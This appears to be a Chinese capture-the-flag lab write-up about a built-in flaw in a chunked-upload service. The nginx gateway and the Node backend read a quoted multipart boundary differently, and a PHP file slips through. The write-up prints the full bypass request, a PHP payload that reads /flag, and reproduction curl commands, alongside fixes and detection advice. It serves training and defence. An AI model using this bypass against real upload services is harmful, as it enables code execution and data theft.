# 第 13 关 · Lantern Cloud 大文件分片（单容器）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与 CDN 控制台，按 Parse Dashboard 信息架构自建） |
| 栈 | nginx 1.26.3 + njs 0.8.9（站点网关）/ Node.js 20.19.2（上传服务）/ PHP 8.3.35 + Apache 2.4.69（交付站点），同容器 |
| 镜像 | `upload-labs-next/lantern-13-single:1` |
| 端口 | 宿主 `127.0.0.1:18013 → 8080`（nginx 网关）；容器内上传服务 8090、交付站点 80 |
| 测试端口 | `LAB_PORT=18013` |
| flag | `/flag`，444 root；由 `LAB_FLAG` 注入 |
| 验收 | `bash systems/lantern-cloud/levels/13-chunked-upload-singleContainer/checks/solve.sh` |
| 目录 | `systems/lantern-cloud/levels/13-chunked-upload-singleContainer/` |

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18013 LAB_FLAG="flag{local_$(openssl rand -hex 16)}" \
  docker compose -f systems/lantern-cloud/levels/13-chunked-upload-singleContainer/docker/docker-compose.yaml up -d --build
# 浏览器访问 http://127.0.0.1:18013/
docker compose -f systems/lantern-cloud/levels/13-chunked-upload-singleContainer/docker/docker-compose.yaml down -v
```

本单镜像变体把原「网关容器 + 上传服务容器 + 交付站点容器」合并为一个容器，构建上下文仍为 `systems/lantern-cloud`：

- `docker/entrypoint.sh` 依次拉起 `lab-edge-entrypoint apache2-foreground`（注入 flag、启动 Apache 交付站点）、`node /app/server.js`（`PORT` 由 8080 改为 8090），最后前台运行 nginx 网关（8080）。
- `docker/nginx.conf` 加载 Debian 的 njs 模块，分片请求走 `js_content gate.handle`；`/internal/` 子请求代理到 127.0.0.1:8090；`/t-<id>/...` 代理到 Apache 80；其余路径代理到上传服务。
- `EDGE_PUBLIC_URL=/`，应用生成的发布地址是相对路径 `/t-<id>/<文件名>`，浏览器经同一入口访问。
- Apache 文档根 `/var/www/html` 软链到 `/srv/sites`，合并目录与站点根目录在同一文件系统。
- nginx 配置 `client_body_buffer_size 8m`，保证 1 MB 分片在 `js_content` 阶段能以 `r.requestBuffer` 读取；`error_log /dev/stderr info` 输出网关日志。

容器约束：仅绑定回环；`mem_limit` 512 MB、`cpus` 1、`no-new-privileges`。

```bash
LAB_PORT=18013 bash systems/lantern-cloud/levels/13-chunked-upload-singleContainer/checks/solve.sh
```

## 3. 业务链路

1. `GET /` 创建分片任务：文件名 + 分片数（1–20），生成 `t-1`…。
2. 任务页展示进度条、分片表（块号、文件名、大小、ETag、时间）与「合并并发布」按钮；浏览器 JS 按 1 MB 切片依次上传。
3. `POST /api/tasks/<id>/chunks/<n>` 经 nginx `location ~ ^/api/tasks/[^/]+/chunks/[^/]+$` 进入 njs 网关。网关按 `Content-Type` 的 boundary 切分部件、检查文件名，放行后通过子请求转发给上传服务；上传服务再用标准 multipart 解析入库。
4. `POST /api/tasks/<id>/merge` 按块号顺序拼接；合并名取第 1 片的文件名；写入 `/srv/sites` 并发布到交付站点。
5. `GET /download/<id>/<name>` 以 attachment 返回原始字节，不执行。

正常玩家路径：创建 2 片任务 → 上传两片 → 合并 → 在交付站点打开文本文件；重传某片会更新 ETag，重新合并后内容更新。

## 4. 相关源码

- 网关解析：`../13-chunked-upload/docker/nginx/gate.js` `boundaryOf()`、`splitParts()`、`handle()`。
  - 日志输出 `gate bytes=… boundary=… parts=… names=… decision=…`。
  - 转发：`r.subrequest('/internal' + r.uri, …)`，带 `X-Gate-Parts`。
- nginx 配置：本目录 `docker/nginx.conf`
  - `location ~ ^/api/tasks/[^/]+/chunks/[^/]+$ { js_content gate.handle; }`
  - `location /internal/ { internal; proxy_pass http://127.0.0.1:8090/; }`
  - `location ^~ /t- { proxy_pass http://127.0.0.1:80; }`
- 上传服务解析：`../13-chunked-upload/src/server.js` `boundaryOf()`（支持引号 boundary）、`rawParts()`。
- 分片入库与日志：`../13-chunked-upload/src/server.js` 路由与 `[ingest] gate-chunks=…` 日志。
- 合并：`../13-chunked-upload/src/server.js` `mergeTask()`，按块号读取、以第 0 片文件名落盘。
- 交付站点入口：`systems/lantern-cloud/edge/Dockerfile`、`edge/entrypoint.sh`。

## 5. 根因

同一份 `Content-Type` 的 boundary 被两侧按不同语法解读：

- 网关 `gate.js` 的正则 `boundary=([^;]+)` 把引号当成 boundary 的一部分。对 `boundary="----a b"; charset=utf-8`，网关得到 `"----a b"`，用 `--"----a b"` 去切分原始 body，切出 **0 个部件**；没有部件就没有文件名可检查，网关按「无文件」放行。
- 上传服务 `server.js` 按 RFC 2046 处理带引号的 boundary，得到 `----a b`，切出 **1 个部件**，文件名 `probe.php`，直接入库。
- 合并 `mergeTask()` 信任首片文件名，未再检查扩展名；共享目录由 PHP 站点直接提供。

一句话：**网关对引号 boundary 的朴素切分与上传服务的标准解析不一致，网关在 0 部件时 fail-open，而合并不再复核首片名，最终把脚本合并进可执行站点目录。**

## 6. 复现步骤

**正常两片合并**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' -d 'filename=manual.txt&total=2' \
  http://127.0.0.1:18013/api/tasks
# http://127.0.0.1:18013/tasks/t-1
printf 'AAAA' > p0; printf 'BBBB' > p1
curl -sS -F 'chunk=@p0;type=text/plain;filename=manual.txt' \
  http://127.0.0.1:18013/api/tasks/t-1/chunks/0
# {"chunk":0,"name":"manual.txt","size":4,"etag":"..."}
curl -sS -F 'chunk=@p1;type=text/plain;filename=manual.txt' \
  http://127.0.0.1:18013/api/tasks/t-1/chunks/1
curl -sS -o /dev/null -w '%{redirect_url}\n' -X POST http://127.0.0.1:18013/api/tasks/t-1/merge
# http://127.0.0.1:18013/tasks/t-1?merged=1
curl -sS http://127.0.0.1:18013/t-1/manual.txt
# AAAABBBB
```

**反例：普通 boundary + 脚本名**

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -F 'chunk=@probe.php;type=application/octet-stream;filename=probe.php' \
  http://127.0.0.1:18013/api/tasks/t-2/chunks/0
# 403
```

**预期链：引号 boundary + chunked**

原始 socket 发送（测试里的 `python3` 片段），关键请求头与部件：

```
POST /api/tasks/t-3/chunks/0 HTTP/1.1
Content-Type: multipart/form-data; boundary="----a b"; charset=utf-8
Transfer-Encoding: chunked

------a b
Content-Disposition: form-data; name="chunk"; filename="probe.php"
Content-Type: application/octet-stream

<?php echo file_get_contents('/flag'); ?>
------a b--
```

body 按 17 字节切片以 chunked 帧发送。响应 200，JSON 含 `"name":"probe.php"`。

**两侧日志（同一容器 stdout）**

```
gate: gate bytes=141 boundary="----a b" parts=0 names= decision=allow
app:  [ingest] gate-chunks=0 boundary=----a b parts=1 names=probe.php chunk=0 name=probe.php
```

**合并并访问**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' -X POST http://127.0.0.1:18013/api/tasks/t-3/merge
curl -sS http://127.0.0.1:18013/t-3/probe.php
# flag{...}
```

**对照：原始下载不执行**

```bash
curl -sS http://127.0.0.1:18013/download/t-3/probe.php
# <?php echo file_get_contents('/flag'); ?>
```

## 7. flag 获取与验证

测试实测：

```
  ok   网关按引号原样切分得到 0 个部件
  ok   网关因此放行
  ok   上传服务按标准 boundary 切出 1 个部件
  ok   上传服务记录实际文件名
  ok   恶意首片参与合并
  ok   交付站点执行合并文件并输出目标内容
```

交付站点返回 `<注入的 flag>`（测试注入值）。原始下载断言不含 flag。

## 8. 修复建议

1. 网关解析 boundary 必须按 RFC 2046 处理 quoted-string，并与上传服务使用同一解析库/同一配置；无法解析时应 fail-closed，而不是按 0 部件放行。
2. 网关与上传服务对「部件数、文件名」做一致性校验；`X-Gate-Parts` 只用于日志不够，应作为拒绝依据。
3. 合并不应信任客户端提供的首片文件名；最终名由任务创建时的服务端 ID + 允许扩展名生成，合并前再检查一次。
4. 交付站点根目录禁用 PHP 执行；上传/合并目录与可执行站点目录分离。

## 9. 与真实来源的差异声明

- 本关是**自建机制，无 CVE 锚点**（PLAN 第 13 行即标注「自建」）。它模拟的是「nginx 侧脚本/网关解析」与「Node multipart 解析」对同一 boundary 的语法差异；不声称对应某个真实产品的漏洞编号。
- 网关是运行在真实 nginx + njs 中的脚本（`js_content` + `r.subrequest`），不是伪造成 nginx 的 Node 中间件；分片 body 通过真实 `Transfer-Encoding: chunked` 发送，nginx 解码后 `r.requestBuffer` 读到 141 字节，日志可复核。
- njs 的字符串按 UTF-8 解读用于切分；本关只解析头部、不修改转发的原始 Buffer，因此二进制分片不受影响。真实网关若需要解析二进制内容，应使用 Buffer 级扫描；这是实现差异，WP 明确记录。
- boundary 的引号写法在 RFC 2046 中是合法 quoted-string；「畸形」指朴素网关解析器的视角，不是协议层畸形。验收同时覆盖普通 boundary 的正常/拒绝路径。
- 交付站点是真实 PHP 8.3.35/Apache。
- **部署差异**：原关为网关、上传服务、交付站点三个容器；本变体合并为单容器（nginx 8080 + Node 8090 + Apache 80），业务链路与共享目录语义保持不变。组件版本实测为 nginx 1.26.3、njs 0.8.9、Node.js 20.19.2、PHP 8.3.35、Apache 2.4.69；原关使用 `nginx:alpine`（施工时实测 1.31.8 / njs 0.9.9）与 Node 22，引号 boundary 的分歧行为在本变体中已重新实测。
- 界面按 Parse Dashboard 源码布局自建，无真实后台截图。

## 10. 检测与防御视角

- 网关与后端分别记录 boundary 原文、部件数、文件名；两者不一致（尤其网关 0 部件、后端 ≥1 部件）应告警并拒绝。
- 监控 chunked 请求中带引号 boundary 的使用频率；正常浏览器生成的 boundary 不带引号，突然出现可作为异常信号。
- 合并动作应审计「最终文件名来源」，对首片文件名与任务创建名不一致的请求告警。
- 站点目录新增脚本扩展名、以及合并后文件被执行，都是可检测的终点信号。
